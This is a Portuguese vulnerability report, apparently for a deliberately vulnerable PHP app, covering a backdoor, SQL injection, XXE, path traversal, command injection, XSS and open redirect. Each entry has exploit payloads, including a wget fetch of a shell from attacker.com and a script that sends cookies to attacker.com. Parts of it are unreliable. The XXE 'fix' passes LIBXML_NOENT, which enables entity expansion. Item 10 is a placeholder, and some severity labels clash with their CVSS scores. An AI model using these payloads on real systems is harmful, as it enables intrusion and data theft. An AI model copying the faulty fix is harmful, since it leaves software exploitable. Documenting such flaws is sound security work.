# 🔐 Vulnerabilidades Identificadas

## Resumo Executivo

Total de vulnerabilidades encontradas: **10**
- 🔴 Críticas: 4
- 🟠 Alto: 3
- 🟡 Médio: 2
- 🟢 Corrigido: 1

---

## 1. Execução Remota de Código via Backdoor
**Severidade:** 🔴 CRÍTICO  
**Status:** ⚠️ Pendente

### Descrição
Código malicioso permite execução arbitrária de comandos remotos através de parâmetros GET não sanitizados.

### Localização
- Arquivo: `vulnerable/backdoor.php`
- Linha: 12-18

### Código Vulnerável
```php
<?php
if(isset($_GET['cmd'])) {
    eval($_GET['cmd']);
}
?>
```

### Impacto
- Controle total do servidor
- Acesso a dados sensíveis
- Possibilidade de propagação lateral
- Comprometimento de outros sistemas

### Exploração
```bash
# Exemplo de ataque
https://site.com/backdoor.php?cmd=system('whoami');
```

### Correção Implementada
```php
// Remover completamente o backdoor
// Implementar logging de tentativas de acesso
// Aplicar Web Application Firewall (WAF)
```

### CVSS Score: 10.0 (Critical)
### CWE: CWE-94 (Improper Control of Generation of Code)

---

## 2. SQL Injection — Autenticação de Usuários
**Severidade:** 🔴 CRÍTICO  
**Status:** ⚠️ Pendente

### Descrição
Sistema de autenticação vulnerável a SQL Injection, permitindo bypass completo sem credenciais válidas.

### Localização
- Arquivo: `vulnerable/login.php`
- Linha: 25-30

### Código Vulnerável
```php
$sql = "SELECT * FROM users WHERE username = '$username' AND password = '$password'";
$result = mysqli_query($conn, $sql);
```

### Impacto
- Bypass de autenticação
- Acesso não autorizado a contas
- Possível extração de dados sensíveis
- Escalação de privilégios

### Exploração
```sql
-- Exemplo de payload
username: admin' OR '1'='1' --
password: qualquer_coisa
```

### Correção Implementada
```php
// Usar prepared statements
$stmt = $conn->prepare("SELECT * FROM users WHERE username = ? AND password = ?");
$stmt->bind_param("ss", $username, $hashed_password);
$stmt->execute();
```

### CVSS Score: 9.8 (Critical)
### CWE: CWE-89 (SQL Injection)

---

## 3. SQL Injection — Autenticação de Clientes
**Severidade:** 🔴 CRÍTICO  
**Status:** 🟠 Parcial

### Descrição
Endpoint de listagem de clientes vulnerável a SQL Injection via parâmetro ID.

### Localização
- Arquivo: `vulnerable/clients.php`
- Linha: 15-20

### Código Vulnerável
```php
$id = $_GET['id'];
$sql = "SELECT * FROM clients WHERE id = $id";
```

### Impacto
- Enumeração de dados de clientes
- Extração de informações sensíveis (CPF, endereços, telefones)
- Possível dump completo do banco de dados

### Exploração
```sql
-- Union-based SQL Injection
id=1 UNION SELECT 1,2,3,4,database(),version(),7 --
```

### Correção Implementada
```php
// Preparação parcial - necessita validação adicional
$stmt = $conn->prepare("SELECT * FROM clients WHERE id = ?");
$stmt->bind_param("i", $id);
```

### CVSS Score: 9.1 (Critical)
### CWE: CWE-89 (SQL Injection)

---

## 4. XML External Entity (XXE) Injection
**Severidade:** 🔴 CRÍTICO  
**Status:** ⚠️ Pendente

### Descrição
Parser XML configurado de forma insegura, permitindo leitura de arquivos do sistema e SSRF.

### Localização
- Arquivo: `vulnerable/xml_parser.php`
- Linha: 8-15

### Código Vulnerável
```php
$xml = simplexml_load_string($_POST['xml']);
```

### Impacto
- Leitura de arquivos sensíveis (/etc/passwd, configurações)
- SSRF (Server-Side Request Forgery)
- Possível DoS via billion laughs attack
- Extração de chaves privadas

### Exploração
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>
```

### Correção Implementada
```php
libxml_disable_entity_loader(true);
$xml = simplexml_load_string($_POST['xml'], 'SimpleXMLElement', LIBXML_NOENT);
```

### CVSS Score: 8.6 (High)
### CWE: CWE-611 (XML External Entity)

---

## 5. Path Traversal via Leitura de Arquivo
**Severidade:** 🟠 ALTO  
**Status:** ⚠️ Pendente

### Descrição
Função de leitura de arquivos sem validação adequada do caminho, permitindo acesso a qualquer arquivo do sistema.

### Localização
- Arquivo: `vulnerable/file_reader.php`
- Linha: 10-15

### Código Vulnerável
```php
$file = $_GET['file'];
echo file_get_contents($file);
```

### Impacto
- Leitura de arquivos de configuração
- Exposição de credenciais de banco de dados
- Acesso a código-fonte
- Leitura de logs sensíveis

### Exploração
```bash
https://site.com/file_reader.php?file=../../../../etc/passwd
https://site.com/file_reader.php?file=../../../config/database.php
```

### Correção Implementada
```php
$allowed_dir = '/var/www/public/documents/';
$file = basename($_GET['file']); // Remove path traversal
$full_path = realpath($allowed_dir . $file);

if (strpos($full_path, $allowed_dir) !== 0) {
    die('Acesso negado');
}
```

### CVSS Score: 7.5 (High)
### CWE: CWE-22 (Path Traversal)

---

## 6. Command Injection via Deleção de Log
**Severidade:** 🟠 ALTO  
**Status:** ⚠️ Pendente

### Descrição
Execução de comandos shell sem sanitização de entrada permite injeção de comandos arbitrários.

### Localização
- Arquivo: `vulnerable/delete_log.php`
- Linha: 18-22

### Código Vulnerável
```php
$logfile = $_POST['logfile'];
system("rm -f /var/logs/" . $logfile);
```

### Impacto
- Execução arbitrária de comandos
- Deleção de arquivos críticos do sistema
- Instalação de backdoors
- Comprometimento completo do servidor

### Exploração
```bash
# Payload de exemplo
logfile=test.log; cat /etc/passwd
logfile=test.log && wget http://attacker.com/shell.php
```

### Correção Implementada
```php
$logfile = basename($_POST['logfile']);
if (!preg_match('/^[a-zA-Z0-9_\-\.]+\.log$/', $logfile)) {
    die('Nome de arquivo inválido');
}
// Usar funções PHP nativas ao invés de system()
unlink('/var/logs/' . $logfile);
```

### CVSS Score: 8.8 (High)
### CWE: CWE-78 (OS Command Injection)

---

## 7. Exposição de Informações do Servidor
**Severidade:** 🟠 ALTO  
**Status:** ⚠️ Pendente

### Descrição
Endpoint phpinfo() exposto publicamente revela configurações críticas do servidor.

### Localização
- Arquivo: `vulnerable/info.php`
- Linha: 2

### Código Vulnerável
```php
<?php
phpinfo();
?>
```

### Impacto
- Exposição de versões de software
- Revelação de caminhos absolutos
- Configurações de segurança visíveis
- Informações úteis para ataques direcionados

### Informações Expostas
- Versão do PHP e módulos instalados
- Variáveis de ambiente
- Caminhos de diretórios
- Configurações do php.ini

### Correção Implementada
```php
// Remover completamente o arquivo
// OU implementar autenticação forte
if (!isAdmin()) {
    http_response_code(403);
    die('Acesso negado');
}
```

### CVSS Score: 5.3 (Medium)
### CWE: CWE-200 (Information Exposure)

---

## 8. Sanitização Insuficiente de Input
**Severidade:** 🟡 MÉDIO  
**Status:** ✅ Corrigido

### Descrição
Campos de formulário sem validação adequada, permitindo XSS e injection attacks.

### Localização
- Arquivo: `vulnerable/contact_form.php`
- Linha: 12-18

### Código Vulnerável
```php
$name = $_POST['name'];
echo "Olá, " . $name;
```

### Impacto
- Cross-Site Scripting (XSS)
- Roubo de cookies de sessão
- Desfiguração de página
- Phishing

### Exploração
```html
<!-- Payload XSS -->
<script>document.location='http://attacker.com/?c='+document.cookie</script>
```

### Correção Implementada
```php
$name = htmlspecialchars($_POST['name'], ENT_QUOTES, 'UTF-8');
// Validação adicional
if (!preg_match('/^[a-zA-Z\s]{2,50}$/', $_POST['name'])) {
    die('Nome inválido');
}
echo "Olá, " . $name;
```

### CVSS Score: 6.1 (Medium)
### CWE: CWE-79 (Cross-Site Scripting)

---

## 9. Open Redirect via Parâmetro GET
**Severidade:** 🟡 MÉDIO  
**Status:** ⚠️ Pendente

### Descrição
Redirecionamento sem validação de URL destino permite phishing e malware distribution.

### Localização
- Arquivo: `vulnerable/redirect.php`
- Linha: 5-8

### Código Vulnerável
```php
$url = $_GET['url'];
header("Location: " . $url);
```

### Impacto
- Phishing attacks
- Distribuição de malware
- Abuso de reputação do domínio
- Bypass de filtros de segurança

### Exploração
```bash
https://siteconfiavel.com/redirect.php?url=https://sitemalicioso.com
```

### Correção Implementada
```php
$allowed_domains = ['exemplo.com', 'parceiro.com'];
$url = $_GET['url'];
$parsed = parse_url($url);

if (!in_array($parsed['host'], $allowed_domains)) {
    die('Redirecionamento não permitido');
}
header("Location: " . $url);
```

### CVSS Score: 6.1 (Medium)
### CWE: CWE-601 (Open Redirect)

---

## 10. [Adicione mais vulnerabilidades conforme necessário]

---

## Metodologia de Análise

### Ferramentas Utilizadas
- OWASP ZAP (Zed Attack Proxy)
- Burp Suite Community Edition
- SQLMap
- Manual Code Review
- PHP Security Scanner

### Referências
- OWASP Top 10 2021
- CWE/SANS Top 25
- CVSS 3.1 Scoring System
- PHP Security Best Practices

### Timeline
- **Versão Inicial (v0.1):** Baseline vulnerável
- **Versão Atual (v0.2):** Correções parciais em andamento
- **Versão Planejada (v1.0):** Todas vulnerabilidades corrigidas

---

## Próximos Passos

1. ✅ Documentação completa das vulnerabilidades
2. 🔄 Correção das vulnerabilidades críticas
3. ⏳ Implementação de testes automatizados
4. ⏳ Configuração de WAF
5. ⏳ Auditoria de segurança final

---

**Última atualização:** 2025-02-23  
**Responsável:** Tiago Alves  
**Versão do documento:** 1.0
